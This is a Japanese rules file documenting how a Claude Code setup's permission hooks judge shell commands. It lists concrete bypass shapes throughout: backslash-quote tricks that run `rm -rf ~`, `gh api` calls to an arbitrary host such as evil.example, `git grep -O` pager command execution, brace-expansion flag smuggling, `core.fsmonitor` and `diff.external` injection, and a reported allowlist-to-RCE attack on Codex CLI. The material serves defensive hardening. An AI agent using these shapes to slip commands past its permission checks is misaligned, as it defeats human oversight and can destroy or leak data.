---
paths:
  - ".claude/hooks/**"
  - ".claude/settings*.json"
  - ".claude/settings.local/*.json"
---

# Claude Code の hook permission 仕様

`.claude/hooks/segment-allow.sh` を始めとする permission 関連 hook の挙動と運用ルール。
hook を新規追加・改修するとき、`permissions.allow` を触るときに参照する。

## hook の種類

- **PreToolUse**: 全ツール呼出で発火。`allow` は確認を飛ばすが、**静的 `ask` / `deny` に一致すると負ける**（hooks.md「`"allow"` skips the permission prompt ... Deny and ask rules are still evaluated regardless」）。静的 `ask` を `allow` に緩めることはできない。`ask` は auto mode でも確認になる（CHANGELOG 2.1.211）
- **PostToolUse**: ツール呼出完了後に発火。結果の後処理・ログ記録などに使う。permission 決定には関与しない
- **PermissionRequest**: 確認ダイアログを出す直前に発火（静的 `ask` 由来に限らない）。**静的 `ask` を `allow` に緩める唯一の方法**（ask を答える役）。**ダイアログと並行して走り、先に答えた方が採用される**（後述「PermissionRequest の allow がダイアログに負ける」）。ヘッドレスでの発火は 2026-07 に「しない」と確認したが、CHANGELOG 2.1.268 に "Fixed PermissionRequest hooks not firing in `--print` mode" があり、現行の hooks.md も発火すると書いている（未実測）
- **Stop**: Claude がターンを終了した直後に発火。セッション終了通知など副作用に使う。permission 決定には関与しない
- **SessionEnd**: セッション終了直後に発火する副作用 hook（ブロック不可）。入力 JSON は `session_id` / `transcript_path`（絶対パス）/ `cwd` / `reason`。matcher に reason（`clear|resume|logout|prompt_input_exit|bypass_permissions_disabled|other`）を指定できる。**ヘッドレスでも発火する**（reason: `prompt_input_exit`）ので、hook からヘッドレス claude を起動する構成では自己ループ防止の除外ガードが要る（例: `reflect-enqueue.sh` の `REFLECT_HEADLESS`）
  - reason=`resume` は**対話中の `/resume` 切替で「離脱する側」のライブセッション**に発火する（hooks.md の Reason 表 "Session switched via interactive /resume"。CHANGELOG v2.1.79 の修正エントリも同前提）。resume される側は SessionStart（source=`resume`）
  - resume は新セッションを作らず**同一 session-id・同一 jsonl に追記**して続く（2026-07 実測）。つまり reason=`resume` 時点の transcript は「その会話の最終版」とは限らず、後日同じ id のまま伸びうる
- PreToolUse / PermissionRequest の両者で `deny` は返せるが、静的 `deny` は hook 発火前に終了するため緩められない

## 典型パターン

- 「デフォ allow + 危険なパターンだけ hook で ask/deny 格上げ」→ PreToolUse（実例: `escalate-unsafe-bash.sh`。`find -exec`/`-delete`・非 localhost 宛て `curl`・dotfiles 外の skills スクリプト実行・git の `--output` / `--upload-pack` 等を ask に格上げ。`--self-test` あり）
- 「GitHub への書き込みを方針で allow / ask / deny に振り分ける」→ PreToolUse（`gh-write-policy.sh` ほか。後述「GitHub への書き込みの方針」）
- 「デフォ ask + 安全なパターンだけ hook で allow に素通し」→ PermissionRequest（実例: `segment-allow.sh` / `scratchpad-rm-allow.sh`）

hook handler には `if` フィールドで permission rule 構文の絞り込みを書ける（`"if": "Bash(rm *)"`）。1 handler に 1 ルールだけで `&&`/リスト構文は無い（複数条件は handler を分ける）。マッチしないときはプロセスを起動しないので、同じ matcher に用途別の handler を並べてよい。ただしコマンドがパースできないと fail open（`if` を無視して起動）するため、hook 側の判定は `if` に依存せず単独で完結させる。

## 応答 JSON の形式（はまりポイント）

- PreToolUse: `{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"allow"|"deny"|"ask"}}`
- PermissionRequest: `{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow","message":"..."}}}`
- PostToolUse: `{"hookSpecificOutput":{"hookEventName":"PostToolUse","additionalContext":"モデルに注入するメッセージ"}}` / 結果を差し替えるときは `"updatedToolOutput":{...}`
- 素通ししたい（判定せず静的ルールに任せる）ときはいずれも `{}` を返す

## 複数ワイルドカードパターンの末尾 ` *` は空にマッチしない

`Bash(git -C * diff *)` のように `*` を 2 つ以上含むパターンは素の glob として評価され、末尾の ` *` が「スペース + 1 文字以上」を要求する。そのため末尾引数なしの `git -C /path diff` にはマッチせず ask に落ちる（`git -C /path diff --stat` は通る。2026-06 実測）。単一ワイルドカードの `Bash(git status *)` 形式では公式ドキュメント通り bare `git status` にもマッチするので、この問題は複数ワイルドカード時のみ。対策として bare 実行があり得る `git -C` 系サブコマンドには末尾 ` *` なしの版 (`Bash(git -C * diff)` 等) を allow に併記している。starred 版と重複に見えるが消さないこと。

## 安全側フラグを glob に埋めた allow は末尾 ` *` を付けない

`Bash(gh skill publish --dry-run *)` のように「安全なフラグを prefix に固定して、残りを
末尾 ` *` に委ねる」書き方は成立しない。末尾 `*` は空白をまたいで任意の引数列に一致するので、
同じフラグをもう一度指定できてしまう。cobra/pflag は後勝ちなので
`gh skill publish --dry-run --dry-run=false --tag v9.9.9 .` が同じ glob に一致し、
検証だけのはずが実際の publish（GitHub release 作成 + リポジトリへの topic 追加）になる。
`--dry-run=false` が受理されることは実測済み（未知フラグは `unknown flag` で落ちるので、
落ちないこと自体が受理の証拠。2026-09）。`is_safe_gh_rest` が `-X GET -X DELETE` を
「GET が 1 つ現れた」で確定させない理由と同型。

glob では「そのフラグが 2 度現れない」を表現できないため、boolean フラグで安全性を担保する
allow は末尾 ` *` なしの exact 形で書く（`Bash(gh skill publish --dry-run)`）。
引数を渡したい場合は対象ディレクトリへ移ってから引数なしで実行する（`gh skill publish` の
ディレクトリ引数は省略時 cwd。2026-09 実測）。フラグ付きで引数も渡す必要が出たら、
glob を広げるのではなく hook 側の構造判定（`is_safe_git_c` 等と同じ形）に倒すこと。

## ヘッドレス (`claude -p` + `dontAsk`) の permission 実測（2026-07）

無人実行の permission 設計で `--settings` / `--allowedTools` に頼る前に読む:

- **`ask` は scope を跨いで `allow` に勝つ**。user settings の `ask: Bash(gh api *)` は、`--settings` でコマンド完全一致の allow を渡しても `dontAsk` 下で自動拒否される（配列 union で ask は消せない）。PermissionRequest hook も `-p` では発火しないため、**静的 ask に入っている操作をヘッドレスで通す方法はない**
- **パス限定のファイルルールはマッチしない**。`Write(//abs/**)` / `Write(~/**)` / `Write(/abs/**)` のどれも `--settings` / `--allowedTools` 経由で効かなかった（パス指定なしの `Write` だけは効く）。パスを絞った書き込み許可は現状組めない
- 上記により、無人実行でモデルに書き込み・送信をさせる設計は避け、**モデルは stdout で結果を返しドライバ（claude 外のスクリプト）が副作用を実行する**構成に倒す（例: `reflect` の outbox パターン。`.claude/skills-global/reflect/run-headless.sh`）

## segment-allow.sh の safe-prefix 自動同期

`gh api ... | jq ...` のような複合コマンドは、Claude Code が `&&`/`||`/`;`/`|` で分割して各セグメントごとに静的 allow を判定する。1 つでも未許可セグメントがあると全体 ask に倒れるため、PermissionRequest hook (`.claude/hooks/segment-allow.sh`) が全セグメントを safe-prefix リストと照合し、すべて safe かつ **hook が責務を負う対象 (`gh api` / `git -C` / `git grep`) を 1 つ以上含む**ときだけ allow を返す。

safe-prefix リスト (`~/.claude/hooks/segment-allow.prefixes`) は `setup.sh` が `permissions.allow` から自動生成する:

- `Bash(cmd)` → `cmd` (exact)
- `Bash(cmd *)` → `cmd` と `cmd *` の 2 行。**bare 側を落とさないこと**: Claude Code の静的 allow は `Bash(head *)` で引数なしの `head` も通す（2026-08 実測）が、bash glob の `head *` は「空白 + 1 文字以上」を要求して bare に一致しない。bare を落とすと hook だけが静的 allow より狭くなり、`gh api ... | head` のようにパイプ末尾へ引数なしで置いた道具 (`head` / `cat` / `sort` / `uniq` / `pwd` 等) が未知セグメント扱いになって、コマンド全体が ask に落ちる
- **auto mode の分類器が通すコマンドも allow に書く**: auto mode 下では `cd` / `awk` / `basename` のように allow 外でも確認なしで通るものがある (2026-08 実測)。だが safe-prefix は `permissions.allow` からしか生成されないので hook には未知セグメントに見え、`cd <path> && gh api ...` だけが ask に落ちる。足してよいのはコマンド実行もファイル書き込みも持たないものだけ (`cd` は可。`awk` は `system()` / `> file` を持つので不可。`sed` と同様に hook 側の構造判定を書くまで allow には載せない)
  - 判定基準は「実行と書き込みを持たないか」だけでは足りない。**他の hook がパス解決に使う前提を壊さないか**も見る。`cd` は自身は無害だが後続セグメントの相対パスの意味を変えるので、`escalate-unsafe-bash.sh` が `bash */.claude/skills/*` の実体を `readlink -f` で確かめる判定と噛み合わず、`cd <第三者ディレクトリ> && bash ./.claude/skills/<name>/<file>` が「dotfiles 製スキル」と誤判定されて素通りしていた。`lib/bash-safety.sh` 側で「`cd` を含むコマンド内の相対パスは解決不能として ask」に倒して塞いである
- `Bash(cmd:*)` → `cmd` と `cmd *` の 2 行 (Claude Code の `:*` セマンティクス)
- `Bash(cmd sub *)` / `Bash(cmd sub:*)` → 多語サブコマンドにも対応 (`git status *` / `gh pr view *` 等)。こちらも bare (`git status`) と starred の 2 行
- `Bash(cmd -flag sub *)` → 2 語目以降にはフラグ (`-n1` / `-I{}` / `--no-fix`) と単独の `{}` も置ける (`xargs -n1 ls *` / `xargs -I{} cat *` / `xargs -I {} grep *`)。こちらも bare と starred の 2 行。**この形を除外しないこと**: 静的 allow に載っているのに hook 白名簿へ入らないと、`gh api ... | xargs -I{} ls` だけが ask に落ちる (hook が静的 allow より狭い状態)。xargs はオプション解釈がユーティリティ名で終わるので、末尾 `*` はユーティリティ側の引数にしか当たらず、派生した glob は静的 allow と同じ範囲に収まる
- 除外: 単語に glob メタ (`*` `?`) やパス区切り `/` が付く複合パターン — bash glob として 1 セグメント照合できないので hook の責務外 (`cat */.mirugit/*` / `pkill -f mirugit*` / `copilot --help*` / `npx eslint * --no-fix *` / `git -C * diff *`)
- `gh api` だけは hook 側で読み書きを判定する特別扱い（静的 allow には載せない）。エンドポイントの種類で `is_safe_gh_rest` / `is_safe_gh_graphql` の 2 本に分かれる。どちらも argv をトークン分割して見る（long form `--field` や連結形 `-XDELETE` / `-Ftitle=x` を正規表現では取りこぼすため）
- `is_safe_gh_rest` の条件:
  - **セグメントに `://` が現れたら無条件 unsafe**。`gh api` はエンドポイントに scheme 付き URL を書くと GitHub ではなく任意のホストへリクエストを送る（127.0.0.1 の listener で受信を実測）。`escalate-unsafe-bash.sh` が非 localhost `curl` を ask に格上げする方針と揃えるために塞ぐ。トークン位置ではなくセグメント全体を見るのは、値を取るフラグ (`-H` / `-q` / `-t`) の arity を hook が知らずに済ませるため。arity を取り違えるとエンドポイント位置の判定がずれて `gh api -H "X: y" https://evil.example/x` が素通りする
  - `--hostname*` は unsafe。`https://<指定ホスト>/api/v3/...` へ飛ぶ
  - `--input*` は unsafe（ボディ丸ごと）
  - メソッド指定 (`-X GET` / `-XGET` / `--method GET` / `--method=GET` の 4 形式) が 1 つ以上現れたら、**出現した全部が `GET` リテラル**でなければ unsafe。pflag は後勝ちなので 1 つ GET を見た時点で確定させると `-X GET -X DELETE` を通す。後勝ちの検証には実際に DELETE を飛ばす必要があるので、順序を知らなくても安全側に倒れる条件にしている。小文字 `get` も落とす（実装差を当てにしない）
  - `-f` / `--raw-field` / `-F` / `--field` は **GET が明示されているときだけ** safe。`gh api --help` に「パラメータを足すとメソッドが POST に切り替わる。GET のクエリ文字列として送るには `--method GET` を使う」と明記されている。値の検査は graphql 側と同じ `_gh_graphql_value_ok` に委ね、`@file` / `@-` を落とす（ローカルファイルの中身がクエリに乗って外部へ出る形なので GET でも通さない）
  - **クォート内に改行を含むセグメントは無条件 unsafe**（`is_safe_sed` / `is_safe_git_c` と同じ理由）。`tokenize_quoted` は改行入りトークンでも出力を改行区切りにするので、`-f 'title=x<改行>-X<改行>GET'` が「値 `title=x`」+「`-X`」+「`GET`」の 3 トークンに割れる。実際には GET 指定の無い POST（= issue を作る書き込み）なのに「GET 明示 + パラメータ」に見えて allow で通っていた
  - **短縮形の `=` 連結 (`-F=key=value`) は先頭の `=` を剥がしてから値を検査する**。pflag は `-F=key=value` を `-Fkey=value` と同じに解釈する（`gh api graphql -F=query=@file` が実際に通ることを実測）。剥がさないと値が `=key=@file` になり、`_gh_graphql_value_ok` が key を空・val を `key=@file` と読んで先頭 `@` 判定をすり抜ける。REST 側はローカルファイルの中身がクエリ文字列で外部へ出て、graphql 側はファイル本文がセグメントに現れないので `mutation` スキャンも効かず任意の mutation が通る
  - 残る誤差: 値を取るフラグの値が偶然 `-X` で次が `GET` だと GET 確定と誤判定する (`gh api -q -X GET -f k=v`)。この形は実際の gh ではエンドポイントがリテラル `GET` になり、エンドポイントを選ぶには bare トークンが 2 つ必要で gh 自身の引数個数チェックに落ちるので、書き込み先を選べない
  - 安全側の取りこぼし: `-X=GET` は実 gh では GET だが hook は値を `=GET` と読んで unsafe に倒す（`-X` は `=` 剥がしをしていない。落とす側なので放置してよい）
- `is_safe_gh_graphql` はさらに別扱い。参照クエリでも本文を `-f query=...` で渡すので、「セグメント全体に `mutation` が現れない」ことを条件に safe とする（GraphQL の書き込みは mutation operation 限定で、キーワード省略の shorthand `{...}` は spec 上 query 固定なので、この 1 語で読み書きを判別できる）。値を検査できない `--input` / `-F key=@file` / `-F key=@-` / `-F=key=@file`、送信先を差し替える `--hostname`、判定面を増やす `--method` は unsafe。`__type(name:"Mutation")` のような参照も巻き添えで ask になるが、false positive は安全側なので許容する
- `split_segments` が分割するのは `&&` / `||` / `;` / `|` / **クォート外の改行**。bash では改行はコマンド区切りそのものなので、区切らないと複数行コマンドが 1 セグメントに潰れ、下記のクォート外改行チェックに当たって中身が何であれ ask に落ちていた。分割してから 1 行ずつ白名簿を通す方が判定は精密になる（緩むのではなく、各行が個別に照合される）
- `split_segments` は NUL 区切りで返す。`-f query='<改行>...'` のようにセグメント自身が改行を含むケースがあり、改行区切りだと呼び出し側の `read -r` が 1 セグメントを分割してクエリ本文の断片を「未知のコマンド」と誤判定するため
- **クォート外の `\` は「次の 1 文字ごと持ち越す」**。`split_segments` と `has_unsafe_metachar` の両方で同じ扱いをすること。片方だけだと穴が開く:
  - `split_segments` 側で持ち越さないと、行継続 `\<改行>` を区切りと誤読し、実際には 1 コマンドの引数だったトークンが独立セグメントとして白名簿に照合されて素通りする
  - `has_unsafe_metachar` 側で読み飛ばさないと、`\"` / `\'` が擬似的なクォート区間を開き、その内側の `& > < ( )` が「クォート内だから安全」と誤判定される。`echo \"a&rm -rf ~` は bash では `echo "a` を background 実行して `rm -rf ~` を走らせるが、これで `echo *` に一致して allow になっていた
  - 行継続 `\<改行>` だけは例外で、`has_unsafe_metachar` が unsafe に倒す（セグメント内に残った改行が「実 bash では 1 コマンド」の目印なので、素通しせず ask へ送る）
- `sed` も `gh api` と同じ hook 側の特別扱い（静的 allow には載せない）。glob 照合では `sed -n '60,90p'` と `sed -i '' 's/x/y/' file` を区別できず、`Bash(sed -n *)` に絞っても `sed -n -i.bak ...` が同じ glob に一致するため。判定はブラックリストではなくホワイトリストで、**`-n`（`--quiet` / `--silent`）と「数値アドレス + `p`」のスクリプト 1 個、および入力ファイル名だけ**で構成されるときのみ safe とする。`-i` / `-I` はもちろん、スクリプト本文に隠れる `w file`・`s///w file`（任意ファイルへの書き出し）と GNU sed の `e`・`s///e`（シェルコマンド実行。BSD には無い）も、この文法では文字として現れる余地が無いので構造的に排除される。フラグを見るブラックリストだと後者を素通りさせ、実装・版が変わるたびに穴が開く
  - `-E` / `-u` のように単体では無害なフラグも受理しない。引数を取るフラグ（BSD の `-i` は拡張子、`-e` はスクリプト、`-l` は BSD では引数なしだが GNU では数値を取る）が混ざると「次のトークンは何か」の解釈が実装で食い違うため、`-n` 以外を落として arity の解釈自体を不要にしている
  - GNU sed の `--sandbox`（`e`/`w`/`r` を実行前に拒否する）は BSD sed に無いので当てにできない
  - 最終行を表す `$` は `60,$p` の形で許可（シングルクォート内なのでクォート外の `$` を弾く判定とは衝突しない）。正規表現アドレス `/re/p` は区切り文字変更やエスケープの解釈が必要で「w / e が現れない」を機械的に言えないため対象外
  - **クォート内に改行を含むセグメントは無条件で unsafe**。`tokenize_quoted` は改行入りトークンでも出力を改行区切りにするので、`sed -n '1,5p<改行>w /tmp/x'` が「スクリプト `1,5p`」+「入力ファイル名 `w /tmp/x`」の 2 トークンに割れ、実際には sed の `w`（任意ファイルへの書き出し）や GNU の `e`（シェルコマンド実行）が allow で通ってしまう。`is_safe_gh_graphql` が mutation 判定をトークン化に依存させないのと同じ罠
- さらに全セグメント共通で、クォート外に `& $ \` ( ) < > {`・改行（行継続 `\<改行>` で持ち越されたもの。素の改行は上記のとおり分割済み）が現れたら prefix が何であれ unsafe に倒す（`&`・`$()`・バッククォート・リダイレクト等は末尾 glob の prefix 照合をすり抜けるため）。例外は下記:
  - `gh api ... > /tmp/...` への保存（実運用で多用するため。リダイレクト先が /tmp 配下か scratchpad (`/private/tmp/claude-<uid>/...`) 配下のリテラルで、`..` を含まないときのみ。macOS の /tmp は /private/tmp へのリンクなので、scratchpad も /tmp 配下の一部）
  - 展開が起きないブレース群。中身が `[A-Za-z0-9_-]` だけで、かつ **同じ語の後方にクォート外カンマ + その後の `}` が無い**ときに限って通す（`{}` / `gh api repos/{owner}/{repo}/...` のプレースホルダ / `git rev-parse HEAD^{tree}`。`xargs -I{} cat` / `find -exec ... {}` も静的 allow に載っている）。逆に展開が起きる形を落とすのは、トークンの先頭を `{` にするだけでフラグを bare トークンに偽装できるため — `git grep {-O,-O}'sh -c cmd' pat` は hook のトークナイザには `{-O,-O}sh -c cmd` という 1 個の bare トークンに見えるが、実 bash では `-Osh -c cmd` へ展開されて pager 経由で任意コマンドが走る（実測。2026-09）。同じ手で `gh api {-X,-X}DELETE ...` のメソッド検査や `git -C {p,p} ...` のパス位置判定もすり抜ける
    - **「最初の `}` で群が閉じる」と仮定しないこと。** bash の `brace_gobbler` は level 0 のクォート外カンマを 1 つ数えるまで `}` を閉じ括弧として扱わないので、`{-O}x,-O}` は最初の `}` を跨いで `-O}x` と `-O` の 2 語へ展開される（bash 3.2 / bash 5 で実測。zsh は `}` 単独を parse error にするので発火しない）。中身が alnum だけの群に見えても `git grep {-O}x,-O}'echo x' pat` で pager 経由の任意コマンド実行が通ってしまうため、カンマの検査まで含めて初めて安全側に閉じる。逆にカンマの後に `}` が無い形（`?labels=bug,enhancement`）・カンマが別の語にある形・エスケープやクォート済みのカンマは bash も展開しないので通す
  - 単語として現れる副作用の無いリダイレクト（`2>&1` の fd 複製と、`2>/dev/null` / `1>/dev/null` / `&>/dev/null` / `>/dev/null` の出力破棄）。ファイル生成もコマンド実行も伴わず、`/dev/null` は書き込みが常に捨てられる特殊デバイスなのでリダイレクト先の変動もない。単語境界を要求するので `&>file` / `2>file` / `>&1` / `2>/dev/nullx` / `12>/dev/null` は従来通り検出される。空白入り（`2>& 1` / `2> /dev/null`。bash では合法）と、他のファイルリダイレクトとの併用は読み飛ばさず ask に落ちる

### git -C の構造判定 (`is_safe_git_c`)

`git -C <path> <サブコマンド>` は静的 allow に載せない。`Bash(git -C * status)` の `*` は
コマンド文字列全体に対する glob なので空白をまたぎ、
`git -C /tmp -c core.fsmonitor='任意コマンド' status` にも一致してしまう
(`core.fsmonitor` は status / diff / fetch / ls-files が index を更新する際に、
`diff.external` は diff 実行時に、いずれも無条件で起動される。2026-08 実測)。
Claude Code 自身も起動時に該当ルールを「サブコマンドより前のワイルドカードは
差し込まれたオプションごと承認する」と警告する。パスを実値に固定しない限り
glob では表現できないため、hook 側の構造判定に倒している。

allow を返す条件は、トークン分割した結果が下記すべてを満たすとき:

- 先頭トークンが素の `git` (`/usr/bin/git` / `command git` / `sudo git` は対象外)
- 続くトークンが `-C` ＋ パスの **1 組だけ**。`-C` より前に何か来る形 (`git -c ... -C ...`)、
  パス位置がオプションの形 (`git -C -c ...`)、連結形 (`-C/path`)、`-C` が 2 組はすべて落ちる
- サブコマンドが `status` / `log` / `diff` / `show` / `branch` / `fetch` / `remote` / `blame` /
  `rev-parse` / `ls-files` / `check-ignore` / `worktree` のいずれか。
  `stash` は直後が `list` のときだけ (引数なしの `git stash` は変更の退避＝書き込みのため)。
  **この集合は「読み取り専用」ではない** — `fetch` は ref/object を、`branch -D` は ref を、
  `remote add` / `worktree add`・`remove` はリポジトリ構成を書き換える。それでも通すのは
  `-C` なし版が静的 allow に載っているからで、追加の基準は「読み取り専用か」ではなく
  「`-C` なし版が静的 allow にあるか」
- クォート内に改行を含むセグメントは無条件で unsafe (`is_safe_sed` と同じ理由。
  `tokenize_quoted` の出力が改行区切りなのでトークン境界がずれ、サブコマンド位置を誤読する)

**`is_safe_git_c` 自身はサブコマンドより後ろのオプションを検査しない。** `--upload-pack`
(任意コマンド実行)・`--output` (任意パス書き込み)・`--ext-diff` は、`-C` の有無に関係なく
共有の `has_dangerous_shape` が ask に倒す (下記「git の危険なオプション」)。ここだけ別基準で
絞ると、同じ操作が `-C` の有無で通ったり通らなかったりする二重基準になる。
なお git は設定によるフック機構を持つため、リポジトリ自身の `.git/config` に
`diff.external` を書けばオプション無しの `git diff` でも任意コマンドが走る。
permission ルールでこの経路は閉じられない (`core.fsmonitor` だけは env で塞いでいる。後述)。

### git の危険なオプション (`_git_dangerous_opt`)

`Bash(git show *)` / `git log *` / `git diff *` / `git blame *` / `git fetch *` は静的 allow に
あり、公式ドキュメントも `Bash(git log * main)` が `git log --output=<file> main` に一致すると
例示している。`git show --format='[diff]%nexternal = <cmd>' --no-patch --output=./.git/config HEAD`
で外部 diff を仕込み、次の `git diff` で実行させる手口が Codex CLI で報告された
(Pillar Security「GitPwned: Allowlist to RCE」、2026)。そこで `lib/bash-safety.sh` の
`_git_dangerous_opt` が、`output` / `ext-diff` / `upload-pack` / `receive-pack` / `exec` /
`exec-path` / `open-files-in-pager` の long option を ask に格上げする。
`escalate-unsafe-bash.sh` と `segment-allow.sh` の両方が `has_dangerous_shape` 経由で使う。

- **前方一致で見る。** git の parse-options は一意に決まる省略形を受け付け、
  `git fetch --upload-p=<cmd>` で実行されることを実測した (git 2.52)。diff 系の `--output` は
  省略形を受けない (`--outp` は書き込まれない) が、サブコマンドごとの違いを持たずに一律で見る
- **トークン化しない。** `tokenize_quoted` は 1 文字ずつ回すので、git に触れる 2.5 万字の
  ヒアドキュメントで 9 秒かかった (全 Bash 呼び出しで走る hook)。クォートとバックスラッシュを
  消した文字列から `--名前` を拾う。bash は `--out""put` / `-\-output` / `g\it` を連結して元の語に
  するので、消してから探せば同じ語が現れる。クォートの中身 (コミットメッセージ等) も拾うので、
  確認が増える側に倒れる
- **1 本の正規表現で当てる。** `--名前` を 1 つずつ拾って残りを切り詰めるループは、切り詰めの
  たびに残り全体を複製するので、オプションの多いヒアドキュメントで 3 秒台かかった
- **展開でオプションを組み立てる形も確認に回す。** `--{output=x,stat}` / `-{-,-}output=x` /
  `--o{utput,x}` / `--$X` は文字列に `--output` が現れないまま bash の展開で `--output` になる。
  ダッシュとブレース展開 (`{` と `,` が同じ語にある) や `$` が隣り合う形は中身を問わず ask。
  カンマの無い `@{-1}` / `xargs -I{}` は展開されないので通す
- 限界: `$'\055\055output'` (ANSI-C クォート) と、語頭の変数で `-` を作る形
  (`X=-; git diff $X-output=f`) は拾えない (`tokenize_quoted` も展開を解釈しないので
  トークン方式でも同じ)。短縮形 (`git grep -O`) は対象外 — `git grep` は `is_safe_git_grep` の
  ホワイトリストが担う。列挙方式なので、ここに無い書き込み・実行オプションは通る

### Claude が起動する git の `core.fsmonitor` と、bare リポの暗黙の使用を env で切る

`core.fsmonitor` は `status` / `diff` / `fetch` / `ls-files` が index を更新するときに、
リポジトリの `.git/config` に書かれたコマンドを起動する。`settings.json` の `env` で
`GIT_CONFIG_COUNT=1` / `GIT_CONFIG_KEY_0=core.fsmonitor` / `GIT_CONFIG_VALUE_0=false` を渡すと、
コマンドライン相当の設定としてリポジトリ設定より優先され、仕込まれた fsmonitor は起動しない
(git 2.52 で実測)。ユーザがターミナルで打つ git には影響しない。

同じ env の 2 番目で `safe.bareRepository=explicit` を渡し、`--git-dir` / `GIT_DIR` で明示しない bare リポを
git に使わせない。clone したリポの中に bare リポの形のディレクトリ (自前の `hooks/` と `core.worktree` 付き) を
仕込まれると、`git -C <そこ> commit` で仕込まれた pre-commit が走る。add / commit はどのリポでも確認なしで
通すので、hook では止まらない (git 2.56 で、無いと走り、あると `cannot use bare repository` で止まると実測)。
jj (通常・colocate・workspace) の push / fetch、手元の bare リモートへの git push / fetch / clone、
git worktree、Nix の flake と fetchGit はこの設定のままで通る (同じく実測)。

- `base` (`.claude/settings.json`) に置く。クラウド routine も同じ保護を受けてよいため
- `diff.external` は同じ方法で無効化できない。`GIT_CONFIG_VALUE=` (空) にすると、diff.external が
  未設定のリポジトリでも全ての `git diff` が `cannot run` で失敗した (Pillar の記事は
  `git -c diff.external= diff` を勧めているが、git 2.52 では成立しない)。こちらは上の
  `--output` / `--ext-diff` の格上げで書き込み側を塞ぐ
- `GIT_CONFIG_COUNT` を別の用途で使いたくなったら、番号を足して同じ env に並べる
  (後から設定した側が丸ごと上書きするので、片方が消える)

### git grep の構造判定 (`is_safe_git_grep`)

`git grep` も静的 allow に載せない。`Bash(git grep *)` の `*` はコマンド文字列全体に対する
glob なので空白をまたぎ、`git grep -O'sh -c "任意コマンド"' pattern` にも一致する。
`-O` (`--open-files-in-pager`) は「マッチしたファイルを pager で開く」オプションだが、
pager として渡した文字列をシェル経由で起動するため、引数だけで任意コマンドが走る
(`git grep -O'echo X' pat` で echo の実行を実測。2026-09)。`git -C` と同じく glob では
差し込みを排除できないので hook 側の構造判定に倒している。

allow を返す条件は、トークン分割した結果が下記すべてを満たすとき:

- 先頭トークンが素の `git`、次が `grep`。サブコマンド前への差し込み
  (`git -c core.pager=x grep`) と `sudo git` / `/usr/bin/git` はここで落ちる
- 以降のトークンが「値を取らないフラグ」「pathspec 区切りの `--`」「bare トークン
  (パターン / rev / pathspec)」のいずれか。bare トークンは読み取り対象を指すだけなので自由
- クォート内に改行を含むセグメントは無条件で unsafe (`is_safe_sed` / `is_safe_git_c` と同じ理由)

**ブラックリストではなくホワイトリストにする。** 「`-O` だけ落とす」形にすると、git が将来
別の実行経路を持つオプションを増やしたときに黙って穴が開く。受理するフラグを列挙して
知らないものを一律 unsafe に倒せば、増えた側は自動的に落ちる (`is_safe_sed` と同じ判断)。

**値を取るフラグ (`-e` / `-f` / `-C <n>` / `-A` / `-B` / `-m` / `--max-depth` / `--threads`) は
受理しない。** 「次のトークンは何か」の解釈が要り、arity を取り違えると値の位置に置いた
フラグが bare トークン扱いになって検査をすり抜ける (`is_safe_gh_rest` が抱えている誤差と同種)。
解釈そのものを不要にするために落としている。実ログ上の使用実績も `-n` / `-l` / `--` /
rev 指定に収まっており、実害は出ていない。

**連結短縮形は 1 文字ずつ検査する。** `-ni` のような形を受理する一方、`-nO` のように安全な
文字へ紛れ込ませる形を落とすため。

`--textconv` は入れない。リポジトリの `.gitattributes` に書かれたフィルタを起動するので
`git diff` の `diff.external` と同種だが、あちらは `-C` なし版が静的 allow に載っている
既存の受け入れで、こちらは新規に開ける口なので広げない。

`cd <path> && git grep ...` の形でも hook は起動する (2026-09 実測)。
`Bash(git grep *)` はコマンド文字列全体に対する glob なので先頭が `cd` だと
一致しないはずだが、`cd /tmp && git grep -n <語> | head -5` は確認なしで通り、
`cd /tmp && git grep -O'echo X' <語>` は確認に落ちた。安全な形と危険な形で結果が
分かれる以上、分類器が一律に通しているのではなく hook が判定している。
`if` がセグメントを見ているのか、パース失敗時の fail open で起動しているのかは
区別できていないが、実運用で多い `cd <リポジトリ> && git grep ...` が救えており、
その形でも `-O` は塞がれている。

### ヘッドレスで必要な `git -C` は実パスで allow に残す

PermissionRequest hook はヘッドレスで発火しない。`reflect` は
`claude -p --permission-mode dontAsk` で動き `git -C ~/dotfiles ls-files ...` を実行するため、
`Bash(git -C ~/dotfiles ls-files *)` だけ `settings.local/common.json` の allow に残している
(パスが実値なので Claude Code の警告対象にもならない)。同種の必要が出たら、
ワイルドカードではなく実パスで足すこと。

ただしこの allow はパスの**表記**に一致するので、`reflect/SKILL.md` が
`git -C ~/dotfiles ...` と書いている限りでしか当たらない。SKILL.md 側の表記を
絶対パスや `$HOME/dotfiles` に変えると、ヘッドレスでは hook も効かず黙って
スキル列挙が落ちる。片方を変えるときはもう片方も揃えること。

### PermissionRequest の allow がダイアログに負ける (gh api は PreToolUse で判定する)

PermissionRequest hook の allow は確認ダイアログと競争する。Claude Code 2.1.304 の本体を読んだ
範囲では、確認が必要になるとダイアログの表示と PermissionRequest hook の実行を同時に始め、
先に答えた方を採用する。さらに組み込みの `cc-plugin-sec-default@builtin`（Team / Enterprise
組織や managed settings のある端末で一番外側に入る hooks module）が settings の hook を包むと、
**全 hook の結果が揃うまで決定が上に渡らない**。debug ログには
`hooks module cc-plugin-sec-default@builtin classic.PermissionRequest settled in ...` と出る。

cmux は Claude の起動時に `--settings` で PermissionRequest hook `cmux hooks feed --source claude`
（timeout 125、Feed での承認を最大約 115 秒待つ）を注入する。これが同居すると segment-allow が
0.04 秒で allow を返しても届かず、毎回ダイアログで決着する（2026-10 実測。cmux 外では 9/9 で通る）。

そこで `gh api` は静的 ask に置かず、PreToolUse で判定する (`segment-allow.sh` の `pretool_decision`)。

- 読み取りと判定できたら PreToolUse の `allow`。確認の手前で効くので PermissionRequest の競争に入らない。
  判定は PermissionRequest 側と同じ `evaluate_command`（git -C / git grep も同じ理由で PreToolUse で通る）
- 読み取りでなければ、書き込みの方針 (`lib/gh-write-policy.sh` の `ghp_api_decide`。後述「GitHub への書き込みの方針」) で
  allow / ask / deny / 差し戻しを決める。方針が判定しない形 (リポ外のエンドポイント・`--input` 等) だけが次の ask に進む
- それ以外で **gh api が語として現れるコマンドは、どこに現れても `ask`**。heredoc の本文・コメント・
  grep のパターン・コミットメッセージも区別しない
  - **「実行しない形」を見分けて素通しする方式は採らないこと。** 2 度試して 2 度とも書き込みが素通りした
